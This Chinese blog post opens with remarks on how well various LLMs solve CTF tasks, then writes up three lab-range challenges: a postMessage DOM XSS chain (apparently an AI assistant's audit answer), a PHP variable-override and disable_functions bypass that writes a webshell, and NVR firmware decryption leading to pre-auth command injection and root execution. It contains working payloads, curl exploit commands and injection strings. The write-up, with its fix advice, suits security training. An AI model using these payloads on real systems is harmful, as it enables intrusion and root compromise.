---
title: kn1f3老师靶场实战
author: 9ue33
blog_name: 9ue33's blog
blog_url: https://9ue33.github.io/
source_url: https://9ue33.github.io/post/kn1f3%E8%80%81%E5%B8%88%E9%9D%B6%E5%9C%BA%E5%AE%9E%E6%88%98
published_at: '2026-11-25'
archived_at: '2027-01-01'
category: 05-code-audit
tags:
- 靶场
- ThinkPHP
- PHP
- 代码审计
- disable_functions
summary: 最近一些简单想法
license: 版权归原作者所有
content_hash: sha256:e2f493c8585b63cc08cd83d91b06ede27e24c4e53cf8b4e93f3a8d04ef11a97c
---

> **原文标题**：kn1f3老师靶场实战
> **作者 / 博客**：9ue33（[9ue33's blog](https://9ue33.github.io/)）
> **原文链接**：<https://9ue33.github.io/post/kn1f3%E8%80%81%E5%B8%88%E9%9D%B6%E5%9C%BA%E5%AE%9E%E6%88%98>
> **发布日期**：2026-11-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

先说一说最近大模型测下来的阶段感受（仅代表我个人的刷题感受，纯主观想法）

首先是，模型能力是最关键的，在训练的时候没有安全能力，什么都白谈，境外的比较强，国内minimax有幻觉但是智商还可以，ds相对稳定又便宜速度又快，kimi也很强；其次是，其实harness的选择提升能力不大，有时候攻防可能是kimicode、zcode最快，有时候取证是codex、dsh最快（这里只讨论最快速解题）；再者是，从攻防的角度来说，国产大模型里面ds的相对性价比最好的，ctf拿下flag、realworld拿下root都是较快较准确的，有说法哪家harness配哪家api，自己测下来感觉一般；最后是，要进一步的提升就是，配置好工具环境、插件化很重要，模型也需要题海战术的，多刷题我觉得是会留下肌肉记忆的，skills落地还是很关键的，刷了两个月的取证智能体和不刷的水平相差太多。

然后记录一下这次靶场情况。

## 第一题（代码审计）

题目：帮我进行代码审计看看有没有漏洞1.html

这里只能说一下测的情况

gpt三分钟的样子审出来了，并且验证通过

我测的ds自说自话，幻觉蛮严重的，但是给了提示词之后，重新拉到正轨了

glm5.4不知道是不是删掉了安全能力，有点蛆，审了半天没有审出来

在线gpt中转第一遍没出来，第二遍出来了

答案：

`1.html` 确实存在一条不依赖其他业务代码的 **Self-contained DOM XSS 利用链**。我上一轮审计遗漏了关键的 JavaScript `this` 绑定问题。

高危 · 可形成任意 JavaScript 执行链

核心并不是简单的 `constructor.constructor`，而是三个 JavaScript 特性组合：

1. **多层 .call() 调用造成 this 绑定变化。**
2. **非严格模式下 this === undefined 会回退为 window。**
3. **数组的隐式字符串转换将攻击者代码送入 setTimeout()。**

### 一、XSS PoC

以下代码可以直接在 `1.html` 所在页面的控制台测试，不需要修改源文件：

```javascript
const payload = [   'document.body.innerHTML = "<h1>XSS SUCCESS</h1>"' ];  payload.data = {   api: "receiveMessage",   type: "window",   method: "setTimeout" };  window.postMessage({   type: "common",   method: "request",   result: {     data: {       api: "request",       result: payload     }   } }, "*");
```

**预期结果：** 页面内容被替换为 `XSS SUCCESS`，证明消息中的 JavaScript 在目标页面上下文中执行。

### 跨域触发版本

还可以在另一个域名的页面中使用：

```html
<!DOCTYPE html> <html> <body> <iframe id="victim"         src="https://target.example/1.html"> </iframe>  <script> const frame = document.getElementById("victim");  frame.addEventListener("load", () => {   const payload = [     'document.body.innerHTML = "<h1>XSS SUCCESS</h1>"'   ];    payload.data = {     api: "receiveMessage",     type: "window",     method: "setTimeout"   };    frame.contentWindow.postMessage({     type: "common",     method: "request",     result: {       data: {         api: "request",         result: payload       }     }   }, "*");  }, { once: true }); </script> </body> </html>
```

将 `https://target.example/1.html` 替换为实际测试地址即可。跨域版本要求目标页面允许被 iframe 加载。

### 二、漏洞调用链详解

从跨域消息到 JavaScript 执行

**1. 攻击者发送 postMessage**

type = common，method = request

**2. 第一次 request**

调用 request.call(A, result)

**3. 第二次 request**

调用 receiveMessage.call(undefined, payload)

**4. this 回退到 window**

this[“window”][“setTimeout”]

**5. setTimeout 执行可控 JavaScript**

数组被转换为代码字符串，进入执行入口

### 关键漏洞点 A：两次 request

第 42 行：

```javascript
this[n].call(this.context, e)
```

第一次：

```javascript
A.common.request(event)  // 内部等价于： A.common.request.call(A, result)
```

因为 `A.common.context === A`。

第二次，`request` 中的 `this` 已经变成 `A`：

```javascript
A.receiveMessage.call(A.context, payload)
```

但 `A.context` 未定义，所以实际上是：

```javascript
A.receiveMessage.call(undefined, payload)
```

`A.receiveMessage` 并不是严格模式函数。因此，传入 `undefined` 作为 `this` 时，JavaScript 会将其替换为全局对象 `window`。[MDN](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Function/call?utm_source=chatgpt.com)

这一步就是整个漏洞最隐蔽的地方。

### 关键漏洞点 B：动态函数调用

第 67 行：

```javascript
this[i.type][i.method].apply(     this[i.type],     [t] )
```

由于前面已经让 `this === window`，因此：

```javascript
i.type = "window"; i.method = "setTimeout";
```

实际执行相当于：

```gdscript3
window.setTimeout.apply(window, [payload]);
```

而 `payload` 是带有自定义 `data` 属性的数组：

```javascript
const payload = ["alert(1)"];  payload.data = {   api: "receiveMessage",   type: "window",   method: "setTimeout" };
```

这里还使用了另一个技巧：数组可以携带额外的自有属性，而且这种数据结构可以通过结构化克隆传输。[MDN](https://developer.mozilla.org/en-US/docs/Web/API/Web_Workers_API/Structured_clone_algorithm?utm_source=chatgpt.com)

当浏览器将数组转换为字符串时：

```javascript
String(payload) // "alert(1)"
```

最终，`setTimeout()` 将字符串作为 JavaScript 代码执行。[MDN](https://developer.mozilla.org/en-US/docs/Web/API/Window/setTimeout?utm_source=chatgpt.com)

### 三、另一个可用的 XSS Sink

除了 `setTimeout`，还可以尝试 `document.write`。

只需要修改 payload：

```javascript
const payload = [   '<img src=x onerror="alert(1)">' ];  payload.data = {   api: "receiveMessage",   type: "document",   method: "write" };
```

使用相同的外层 `postMessage` 结构后，最终调用变为：

```javascript
document.write.apply(document, [payload]);
```

这会将数组转换为 HTML 字符串，进入 HTML 解析器，形成另一条 DOM XSS 路径。[MDN](https://developer.mozilla.org/en-US/docs/Web/API/Document/write?utm_source=chatgpt.com)

### 四、实际验证结果

我已经直接读取上传的原始 `1.html`，使用 Node.js VM 执行其中的原始脚本，并通过 `structuredClone()` 模拟消息传输。

本地调用链验证

通过

| 进入 `A.common.request` |  |
| --- | --- |
| 二次 `request` 调用 |  |
| `this` 回退为全局对象 |  |
| 调用到 `setTimeout` |  |
| 数组转换为指定 JS 字符串 |  |
| 模拟执行后设置 XSS 标记 |  |

验证输出包括：

```
api: setTimeout type: object isArray: true converted: window.__xss_marker="RUNNING_IN_TARGET"  MARKER: RUNNING_IN_TARGET
```

这里模拟了浏览器的字符串计时器执行行为。由于当前测试环境的 Chromium 导航受到策略限制，我没有完成真实浏览器的端到端执行测试，因此不把 VM 结果冒充为浏览器实测。浏览器是否允许最终执行还取决于 CSP、Trusted Types 等策略。

### 五、结论

**这是一条完整的、源码层面可追踪的 Self-contained DOM XSS 利用链。**

不需要 `window.lib`、额外注册的业务回调，也不需要修改 `1.html` 的代码。

根本原因是 `request()` 允许对任意对象进行动态方法调用，经过二次调用后，非严格模式的 `this` 绑定把可调用范围扩大到了整个 `window`。

修复时必须同时限制 `request()` 的业务 API 白名单和 `receiveMessage()` 的 `type/method` 白名单，并验证消息来源。仅仅添加 `"use strict"` 可以切断这条特定调用链，但不能根治不安全的动态方法分发。

## 第二题（web）

6min突破，可能得益于前几周一直在刷web题

这台的入口只有一个 Web 端口，页面把 `index.php` 和 `think.php` 的源码原样高亮出来。代码不长，但把「变量覆盖 → 任意函数调用」这条老链路和一份很长的 `disable_functions` 黑名单拼在了一起，剩下的问题就是：在黑名单之外，还有哪些函数能读、能写。

| 项目 | 内容 |
| --- | --- |
| 目标 | 8.160.118.147:31160 |
| 系统 | Linux / Alpine 3.16 容器（K8s pod），PHP 7.4.33 cli-server |
| 初始凭据 | 无 |
| 入口 | Web 源码泄露 |
| 关键点 | `_method` 变量覆盖、`call_user_func` 任意函数调用、`disable_functions` 黑名单缺口、readline 写文件 |

### 0. 侦察

端口上只有一个 PHP 内置服务器，首页直接返回源码：

```bash
curl -i http://8.160.118.147:31160/
```

```
HTTP/1.1 200 OK
X-Powered-By: PHP/7.4.33
Content-type: text/html; charset=UTF-8
```

响应体是 `highlight_file(__FILE__)` 的结果，末尾又 `echo highlight_file('think.php', true)` 把 `think.php` 也一起打了出来。等于题目把审计材料直接递到手上了。

### 1. 源码审计：一个 `_method` 就够了

`index.php` 的关键逻辑：

```php
$_GET = slashes($_GET);
$_POST = slashes($_POST);
$_COOKIE = slashes($_COOKIE);

require 'think.php';
echo highlight_file('think.php', true);

class Request
{
    public $method = '';
    public $filter = [];
    public $server = [];

    public function __construct($options = [])
    {
        foreach ($options as $name => $value) {
            $this->$name = $value;          // 任意属性覆盖
        }
    }

    public function method()
    {
        if (isset($_POST['_method'])) {
            $this->method = $_POST['_method'];
            $this->{$this->method}($_POST); // 任意方法调用
        }
        ...
    }

    public function param($name = null)
    {
        $data = array_merge($_GET, $_POST);
        $data = $this->arrayFilter($data, $this->filter); // 对每个值套过滤器
        $this->writeLog($data);
        ...
    }

    public function arrayFilter($data, $filter)
    {
        if (is_array($data)) { ...递归... }
        if (is_array($filter)) {
            foreach ($filter as $f) {
                if (is_callable($f)) {
                    $data = call_user_func($f, $data); // 任意单参函数调用
                }
            }
            return $data;
        }
        ...
    }
}
```

链路非常直接：

1. `_method=__construct` 让 `method()` 调用 `Request::__construct($_POST)`；
2. 构造函数无条件 `$this->$name = $value`，于是 `filter[]=xxx` 把 `filter` 属性改成一个函数数组；
3. `param()` 把 `$_GET` 和 `$_POST` 合并后交给 `arrayFilter()`，每个标量值都会依次走一遍 `call_user_func`。

也就是说，请求里**任何一个参数值**都会成为被调函数的参数，`filter` 数组还支持链式：前一个函数的返回值直接作为后一个函数的入参。

`think.php` 里另外两个东西是干扰项：

```php
namespace think;

class app
{
    public function invokefunction($function, $vars = [])
    {
        return call_user_func_array($function, $vars);
    }
}

function __include_file($file)
{
    if (strpos($file, '/flag') !== false && strpos($file, ' ') === false) {
        die('没有权限');
    }
    include $file;
}
```

`app::invokefunction` 是非静态方法，`is_callable(['think\app', 'invokefunction'])` 为假，没法从 `arrayFilter` 里直接调；`__include_file` 的 `/flag` 检查看着像防线，后面会看到它其实根本调不到。

### 2. 变量覆盖：任意函数调用

先按最直觉的方式验证：

```bash
curl -s -X POST 'http://8.160.118.147:31160/?s=id' \
  --data '_method=__construct&filter[]=system'
```

没有回显。换成 `phpinfo` 就能打出来，说明覆盖本身是成功的，只是 `system` 被禁了：

```bash
curl -s -X POST 'http://8.160.118.147:31160/?s=1' \
  --data '_method=__construct&filter[]=phpinfo'
```

`phpinfo` 的参数会被当成 flags 传进去（`s=1` 只显示 general 段），要拿完整配置得传 `-1`：

```bash
curl -s -X POST 'http://8.160.118.147:31160/' \
  --data '_method=__construct&filter[]=phpinfo&s=-1'
```

配置里那份黑名单相当长：

```
disable_functions = system,exec,shell_exec,passthru,popen,proc_open,pcntl_exec,
proc_close,proc_get_status,proc_terminate,escapeshellarg,escapeshellcmd,assert,
create_function,register_shutdown_function,set_error_handler,set_exception_handler,
spl_autoload_register,readfile,show_source,file_get_contents,file,fopen,fread,fgets,
fgetss,parse_ini_file,parse_ini_string,scandir,glob,opendir,readdir,dir,chdir,chroot,
getenv,putenv,dl,unlink,rename,copy,symlink,link,chmod,chown
```

命令执行、文件读写、目录枚举基本都被点名了。但黑名单式防御永远差一项——`highlight_file` 还在。

### 3. 唯一的读文件原语：`highlight_file`

`highlight_file` 没被禁，而且它接受绝对路径，正好当文件读取器用：

```bash
curl -s -X POST 'http://8.160.118.147:31160/?s=/etc/passwd' \
  --data '_method=__construct&filter[]=highlight_file'
```

```
root:x:0:0:root:/root:/bin/ash
www-data:x:82:82:Linux User,,,:/home/www-data:/sbin/nologin
```

顺手确认进程身份和目标环境：

```bash
curl -s -X POST 'http://8.160.118.147:31160/?s=/proc/self/status' \
  --data '_method=__construct&filter[]=highlight_file'
```

```
Uid:    0    0    0    0
Gid:    0    0    0    0
```

PHP 以 root 运行；`/proc/mounts` 显示 Alpine 根文件系统 + Kubernetes service account 的 tmpfs，是一个 pod 内的容器。

既然已经是 root，读文件本身没有权限问题，缺的只是**目录枚举**。

### 4. `/flag` 是陷阱，写文件在 readline 里

先试直觉路径：

```bash
curl -s -X POST 'http://8.160.118.147:31160/?s=/flag' \
  --data '_method=__construct&filter[]=highlight_file'
```

无输出。用 `file_exists` 验证：

```bash
curl -s -X POST 'http://8.160.118.147:31160/?s=/flag' \
  --data '_method=__construct&filter[]=file_exists&filter[]=var_dump'
# bool(false)
```

`/flag` 不存在，`__include_file` 里那句 `/flag` 检查就是个幌子。不过顺带还能看清另一件事——这个函数本来也调不到。

#### 4.1 命名空间被 `addslashes` 拆掉

`__include_file` 定义在 `namespace think` 里，完整函数名是 `think\__include_file`。但入口处 `slashes()` 对 `$_GET`/`$_POST`/`$_COOKIE` 做了 `addslashes`，反斜杠会被加倍：

```bash
curl -s -X POST 'http://8.160.118.147:31160/' \
  --data '_method=__construct&filter[]=var_dump' \
  --data-urlencode 'x=think\__include_file'
```

```
string(21) "think\\__include_file"
```

`is_callable('think\\__include_file')` 为假，`__include_file` 永远不会被调用。就算能调到，`include` 对普通文本 flag 也只是把内容输出，和 `highlight_file` 等价。

#### 4.2 黑名单漏了 readline

目录枚举函数（`scandir`/`glob`/`opendir`/`readdir`）全禁了，但黑名单只约束**函数**，不约束**类**：`DirectoryIterator` 仍然可用。问题是要执行 PHP 代码才能 `new` 它。

翻可调用函数列表时注意到 `readline_*` 一条都没禁：

```
readline_add_history
readline_write_history
readline_read_history
readline_clear_history
readline_list_history
```

`php -S` 是单进程，PHP 的 readline 历史在进程内是全局的，能跨请求保留。于是有了一条两段式写文件原语：

1. `readline_add_history($line)` 把一行内容加进历史；
2. `readline_write_history($filename)` 把整份历史写到指定文件。

历史内容同样要过 `addslashes`，所以载荷里不能出现引号和反斜杠。`chr()` 拼字符串即可绕过：

```bash
P='<?php foreach(new DirectoryIterator(chr(47)) as $x){echo $x->getFilename().chr(10);}?>'

# 1) 写入历史
curl -s -X POST 'http://8.160.118.147:31160/' \
  --data '_method=__construct&filter[]=readline_add_history' \
  --data-urlencode "s=$P"

# 2) 历史落盘到 web 根目录
curl -s -X POST 'http://8.160.118.147:31160/' \
  --data '_method=__construct&filter[]=readline_write_history&s=/var/www/html/pk.php'
```

访问探针，根目录一览无余：

```bash
curl -s 'http://8.160.118.147:31160/pk.php'
```

```
..
root
opt
var
usr
...
flag_315e548ad7a9a221
entrypoint.sh
```

目标文件不是 `/flag`，而是根目录下带随机后缀的 `flag_315e548ad7a9a221`。这类靶场经常把 flag 换个名字藏在根目录，目录枚举能力比猜路径重要得多。

### 5. 读取目标文件

还是用 `highlight_file`，直接读：

```bash
curl -s -X POST 'http://8.160.118.147:31160/?s=/flag_315e548ad7a9a221' \
  --data '_method=__construct&filter[]=highlight_file'
```

```
flag{W3b05_flaG6a7a14c54****}
```

### 6. 收尾：这台机器考什么

核心只有一句话：**变量覆盖把参数值变成任意函数入参，而黑名单决定了你还能用什么**。

- `_method=__construct` + `filter[]` 的变量覆盖，是 ThinkPHP 5.x `Request` 类的老问题；只要代码里出现 `$this->$name = $value`、`$this->{$this->method}()`、`call_user_func($f, $data)` 这三件套，就值得直接构造请求验证；
- `disable_functions` 是黑名单，永远有缺口：`highlight_file` 负责读，`readline_*` 负责写，`DirectoryIterator` 这类 SPL 类完全不受函数黑名单影响；
- `/flag` 的 `include` 检查是干扰项，真正的障碍是目录枚举，不是文件读取。

修复建议：不要用请求参数动态设置对象属性或动态调用方法；`filter` 这类安全敏感属性禁止外部可控；`disable_functions` 只是兜底，真正的修复是在代码层去掉任意函数调用的入口。

### 附录：踩过的坑

**坑 0 · `system` 没回显，不是覆盖失败。**
`phpinfo` 能打出来就说明 `filter` 覆盖成功。`error_reporting(0)` 把 `is_callable` 失败后的所有 warning 都吞了，判断依据只能看响应体大小和是否有副作用，不能看报错。

**坑 1 · `phpinfo` 只显示 general 段。**
`filter` 会把参数值原样传给函数，`s=1` 等于 `phpinfo(INFO_GENERAL)`。要完整配置表，传 `s=-1`。

**坑 2 · `think\__include_file` 调不到。**
一开始以为 `addslashes` 只是转义引号，`var_dump` 之后才看到反斜杠被加倍成 `think\\__include_file`。凡是命名空间函数，这条链都过不去；能用的只有全局函数和静态方法。

**坑 3 · `scandir`/`glob` 禁了，但类没禁。**
`disable_functions` 只影响函数符号。只要有代码执行，`DirectoryIterator`/`FilesystemIterator`/`SplFileObject` 都能正常用——这也是为什么“拿到代码执行”比“拿到某个函数”重要。

**坑 4 · `readline_clear_history` 清不掉历史。**
它不接受参数，而这条链固定会塞一个参数进去，调用直接失败。历史只能越积越多，写出去的 webshell 也没法彻底清空（`unlink`/`rename` 都在黑名单里）。收尾时能覆盖就覆盖，覆盖不掉就重置机器。

## 第三题（pwn）

第三题给了一个 NVR 固件升级包和一个 Web 入口。题面写的是「固件升级包存在安全缺陷」，实际链路是：固件解密 → 逆 CGI → 未授权 IPC 转发 → 会话文件伪造 → 特权守护进程 root 执行。中间还有一段被 2 字节魔数带偏的弯路，正好当反面教材。

| 项目 | 内容 |
| --- | --- |
| 目标 | 8.160.118.147:32392（NVR-9000） |
| 附件 | dw-nvr9000_v1.0.1.bin（7,217,184 字节） |
| 入口 | lighttpd/1.4.82 + CGI（x86-64 静态 ELF） |
| 初始凭据 | 无 |
| 关键点 | OpenSSL `Salted__` 封装、squashfs、未授权 IPC 转发、会话文件伪造、nvrcd root 执行 |

### 0. 侦察：先确认它是什么

```bash
curl -s -i http://8.160.118.147:32392/
```

```
HTTP/1.1 200 OK
Server: lighttpd/1.4.82
Content-Type: text/html
...
<meta http-equiv="refresh" content="0;url=/cgi-bin/login.cgi">
<title>NVR-9000</title>
```

登录页走 RSA 加密（jsencrypt），POST 到 `/cgi-bin/login_proc.cgi`；页面还加载了 `crypto.js`，里面有固定 IV `dIgItALwATCHdOG3` 和 `SHA256("nvrsim:"+seed+":"+uid)` 的派生逻辑——这是后面解口令的伏笔。

固件附件第一眼就是 OpenSSL 的封装：

```bash
file dw-nvr9000_v1.0.1.bin
# openssl enc'd data with salted password
xxd -l 16 dw-nvr9000_v1.0.1.bin
# 00000000: 5361 6c74 6564 5f5f 4e34 8fec 10d8 e1d5  Salted__N4......
```

### 1. 固件解密：不要相信 2 字节魔数

一开始的假设是「厂商名的 MD5 当口令」，按 `MD5("Digital Watchdog")` 跑了 OpenSSL EVP（md5/sha1/sha256，文件盐/无盐/零盐）和 PBKDF2，全部不成立。其中某次 md5+EVP 解出来的首块在**偏移 3** 出现 `85 19`（JFFS2 小端魔数），非常像命中。

判断真假用的是 JFFS2 节点头结构：`magic|nodetype|totlen|hdr_crc`，其中 `hdr_crc = crc32(前 8 字节)`。把 9 个「命中」逐个数 CRC，全部失败；再看整包 PKCS7 填充也失败——`85 19` 只是随机碰撞。

拿到通用升级口令 `FocusHnS0801@` 后一把过：

```bash
openssl enc -d -aes-256-cbc -md md5 -pass pass:'FocusHnS0801@' \
  -in dw-nvr9000_v1.0.1.bin -out main.squashfs

file main.squashfs
# Squashfs filesystem, little endian, version 4.0, xz compressed, 7217080 bytes, 1372 inodes
```

```bash
7z x -y main.squashfs -orootfs
# Windows 下 7-Zip 解 squashfs，符号链接项会报 225 个 sub-item errors，正文不受影响
# 或 WSL：unsquashfs -d rootfs main.squashfs

file rootfs/www/cgi-bin/login_proc.cgi
# ELF 64-bit LSB executable, x86-64, statically linked, with debug_info, not stripped
```

> 这题的分水岭是 `not stripped` + DWARF：后面所有判断都来自 `nm`/`objdump`/`strings`，不是盲 fuzz。

### 2. rootfs 先读启动脚本和 Web 配置

`/etc/init.d/nvrboot` 把关键信息全写在明面上（节选）：

```sh
[ -n "$FLAG_ADMIN" ]  || FLAG_ADMIN="flag{Adm1n_p4ss_$(head -c6 /dev/urandom | md5sum | cut -c1-12)}"
[ -n "$FLAG_VIEWER" ] || FLAG_VIEWER="viewer123"
[ -n "$FLAG_ROOT" ]   || FLAG_ROOT="flag{R00t_RCE_$(head -c6 /dev/urandom | md5sum | cut -c1-12)}"

SEED=$(head -c16 /dev/urandom | md5sum | cut -c1-32)
AES_KEY=$(printf 'nvrsim:%s:%s' "$SEED" "$UID_" | sha256sum | cut -d' ' -f1)
AES_IV="6449674974614c7741544348644f4733"   # dIgItALwATCHdOG3
printf '%s:%s' "$AES_KEY" "$AES_IV" > /etc/nvr/aes.key.iv
ENC_ADMIN=$(printf '%s' "$FLAG_ADMIN" | openssl enc -aes-256-cbc -K "$AES_KEY" -iv "$AES_IV" -base64 -A)
WRAPPED=$(printf '%s' "$SEED" | openssl pkeyutl -encrypt -pubin -inkey /tmp/_key/pub2.key.pem | openssl base64 -A)
printf '%s' "$WRAPPED" > /etc/nvr/wrapped_seed.b64
printf '%s\n' "$FLAG_ROOT" > /root/flag.txt; chmod 0400 /root/flag.txt; chmod 0700 /root
```

也就是说：admin 口令就是 flag 本身，seed 随机但被 RSA 包裹；真正的目标文件是 `/root/flag.txt`（0400 root），www 权限读不到，必须拿到 root。

lighttpd 配置里有两个关键点：

```c
server.document-root = "/www"
cgi.assign = ( ".cgi" => "" )
alias.url += ( "/cgi-bin/" => "/www/cgi-bin/" )
alias.url += ( "/api/" => "/www/cgi-bin/" )
$HTTP["url"] =~ "^/api/" {
  cgi.assign = ( "" => "" )          # /api/ 下无扩展名也执行 CGI
}
```

`publicCmd.cgi` 的 main 极短：取 `CONTENT_LENGTH` → `fread` 整个 body → `ipc_call(body)` → 原样输出响应。`ipc_call` 连的是 `/tmp/idp_port`（root 守护进程 `nvrcd`）。也就是说：

```
POST /api/publicCmd  ==  未授权把任意 JSON 转发给 root 的 nvrcd
```

### 3. 未授权面：配置、私钥、包裹的 seed

三个未授权信息泄露拼起来就是完整钥匙串。

配置（含 admin/viewer 的 AES 口令密文）：

```bash
curl -s -X POST http://8.160.118.147:32392/api/publicCmd \
  -d '{"cmd":"setup/general/backup","method":"get"}'
```

```json
{"error":"0","config":{
 "device":{"serial":"NVR9000-A1B2C3","tz":"CST-8","uid":"9f5442977c1f1285156675f4adddbd05"},
 "users":[
  {"name":"admin","perm":"9","hint":"","pwd":"Xjl0RBpxIWVP04QXwZh/EKGcmzi/a2AuhrIkZLqZVIBHQtVSFkzTySRzlkmmmfu4"},
  {"name":"viewer","perm":"4","hint":"viewer","pwd":"P6UtAYIMf3LTs8nCUO4hiA=="}]}}
```

包裹的 seed：

```bash
curl -s -X POST http://8.160.118.147:32392/api/publicCmd \
  -d '{"cmd":"setup/general/cfgkey","method":"get"}'
# {"error":"0","cfgkey":"aWDNqC90WFT+SW3MwZDvMH0zbQkVV+jL..."}
```

`vod.cgi` 未授权页面在源码里内联了 `rsa_priv_key`（PKCS#1 DER base64），把它转成 PEM 后就能解开 cfgkey：

```bash
base64 -d wrapped.b64 > wrapped.rsa
openssl pkeyutl -decrypt -inkey priv1.pem -in wrapped.rsa -out seed.bin
cat seed.bin
# 086bfca0e472d866ac3a67668636455e
```

> 启动脚本写的是 `pub2.key.pem` 包裹，实际部署用页面泄露的 `priv1` 就能解。脚本和部署不一致时，两把私钥都值得试一次。

拿到 seed 后按启动脚本的公式还原口令：

```python
key = sha256(("nvrsim:" + seed + ":" + uid).encode()).hexdigest()
iv  = bytes.fromhex("6449674974614c7741544348644f4733")
pwd = AES.new(bytes.fromhex(key), AES.MODE_CBC, iv).decrypt(base64.b64decode(enc_admin))
# flag{Adm1n_NvR9OOO_adMlne7821****}   （viewer 是 viewer123）
```

### 4. 会话机制：为什么正路登录不好走

CGI 公共库里会话逻辑很朴素：

- `session_create(uid, perm)`：`sid = %08x % (pid*0x9e3779b1 ^ time())`，写 `/tmp/sess_<sid>`，内容 `logn=1 / user=<uid> / perm=<perm>`，并下发 `Set-Cookie: NVRID=<sid>`；
- `session_perm(cookie)`：cookie 必须全为十六进制字符，然后逐行读 `/tmp/sess_<cookie>`，取**最后一个** `perm=` 的值；
- `require_perm(bits)`：`perm & bits`，为 0 就 403。

问题在于 `login_proc.cgi` 每次请求要 5–10 秒（节流），而页面的 `rsa_session_key` 有效窗口很短，取页面再提交经常直接 `session_expired`。admin 口令已经还原，正路登录成功率依然感人。

于是换个角度：**会话文件只是 /tmp 下按 sid 命名的文本**，能不能自己写一个？

### 5. 预认证命令注入：自己写一个 perm=9 会话

`login_proc.cgi` 的 RSA 解密是拼 shell 命令：

```
printf '%%s' "%s" | /usr/bin/openssl base64 -d -A 2>/dev/null \
  | /usr/bin/openssl pkeyutl -decrypt -inkey /tmp/_key/priv.key.pem 2>/dev/null
```

POST 字段被原样塞进**双引号**里，`$()` 会被 shell 展开——预认证命令注入：

```bash
curl -s -X POST http://8.160.118.147:32392/cgi-bin/login_proc.cgi \
  --data-urlencode 'login_type=100' \
  --data-urlencode 'rnd_key=x' \
  --data-urlencode 'enc_key=$(echo perm=9>/tmp/sess_deadbeef)' \
  --data-urlencode 'ses_key=$(echo perm=9>/tmp/sess_deadbeef)' \
  --data-urlencode 'enc_uid=$(echo perm=9>/tmp/sess_deadbeef)' \
  --data-urlencode 'enc_pwd=$(echo perm=9>/tmp/sess_deadbeef)'
```

响应仍然是 `session_expired`，但副作用已经落地。用伪造的 sid 访问需要 `perm&1` 的页面：

```bash
curl -s -o /dev/null -w '%{http_code}\n' -b 'NVRID=deadbeef' \
  http://8.160.118.147:32392/cgi-bin/diag.cgi
# 200（此前是 403）
```

### 6. root：nvrcd 的 system/cert/apply

`diag.cgi` 的那条 `popen` 注入只能拿到 www 权限，读不了 `/root/flag.txt`。root 在守护进程 `nvrcd` 里，它的 `system/cert/apply` 分支逻辑是：

1. 要求 JSON 里 `channel == 2`；
2. 取 `sid` 和 `tmpfile`，`session_perm(sid)` 必须 `> 0` 且 `perm & 1`；
3. `fopen(tmpfile)` → `fread` 内容 → **`system(内容)`**（nvrcd 以 root 运行）；
4. 读固定输出文件，JSON 转义后返回。

所以只要有一个 `perm&1` 的会话，就能让 root 执行任意文件内容。先通过 `cert_upload.cgi` 的未授权上传分支把脚本写到固定路径 `/tmp/webcert/web_cert.crt`（解析规则：`filename="` 之后找 `\r\n\r\n`，内容截到下一个 `\r\n--`）：

```python
script = b'cp /root/flag.txt /www/o.txt;chmod 644 /www/o.txt'
body = (b'--XBOUND\r\nContent-Disposition: form-data; name="cert"; filename="web.crt"\r\n'
        b'Content-Type: application/octet-stream\r\n\r\n' + script + b'\r\n--XBOUND--\r\n')
# POST /cgi-bin/cert_upload.cgi
# {"ok":1,"path":"/tmp/webcert/web_cert.crt"}
```

再用未授权 IPC 触发 root 执行：

```bash
curl -s -X POST http://8.160.118.147:32392/api/publicCmd \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"system/cert/apply","channel":"2","sid":"deadbeef","tmpfile":"/tmp/webcert/web_cert.crt"}'
# {"error":"0","rc":0,"out":""}

curl -s http://8.160.118.147:32392/o.txt
```

```
flag{R00t_NvR9OOO_roOt3372****}
```

### 7. 收尾：这题考什么

一句话：**固件里的静态符号决定了你能逆多深，权限位决定了你该往哪打，而未授权 IPC 把「需要登录」变成了「不需要」。**

- 固件解密先验证整包结构（PKCS7 填充、文件系统 CRC），不要用 2 字节魔数下结论；
- 静态、未剥离的 CGI 优先 `nm`/`objdump` 找 `require_perm`/`session_perm`/`popen`/`system`，比黑盒 fuzz 快一个数量级；
- 会话文件是 `/tmp` 下可预测命名的文本时，优先找任意写原语（命令注入、上传）而不是硬啃登录；
- `perm` 位图先画表：viewer=4 只能过 `perm&0xffff` 的“任意登录用户”页面，`perm&1` 的页面只有 admin=9；root 执行点在守护进程，不在 CGI。

修复建议：不要把私钥/包裹 seed 下发给前端；`/api/` 这类内部 IPC 转发必须鉴权并做命令白名单；任何 `popen/system` 都不要拼接请求字段；会话 ID 使用密码学随机数并校验文件属主；`system/cert/apply` 这类 root 执行点应校验内容签名，而不是执行上传文件的内容。

### 附录：踩过的坑

**坑 0 · `MD5("Digital Watchdog")` 解出 JFFS2 魔数。**
错误假设下 md5+EVP 的首块在偏移 3 出现 `85 19`，肉眼看非常像命中。用 JFFS2 节点头 `hdr_crc = crc32(前 8 字节)` 逐个校验全部失败，整包填充也不对，才确定是碰撞。结论：短魔数只做初筛，最终要靠结构校验。

**坑 1 · 会话 TTL 和节流。**
`login_proc` 单请求 5–10 秒，`rsa_session_key` 窗口很短，取页面后立刻提交也经常 `session_expired`。不要在正路登录上死磕——先看会话文件是不是可写的。

**坑 2 · 启动脚本写 `pub2`，实际 `priv1` 能解。**
`nvrboot` 里 seed 用 `pub2.key.pem` 包裹，实际部署用 `vod.cgi` 泄露的 `priv1` 解密成功。脚本和部署可能不同步，两把都试。

**坑 3 · Windows 下 7-Zip 解 squashfs 报错。**
`7z x` 对符号链接/权限项会报 225 个 sub-item errors，但普通文件和目录完整；需要保留权限时用 WSL 的 `unsquashfs`。
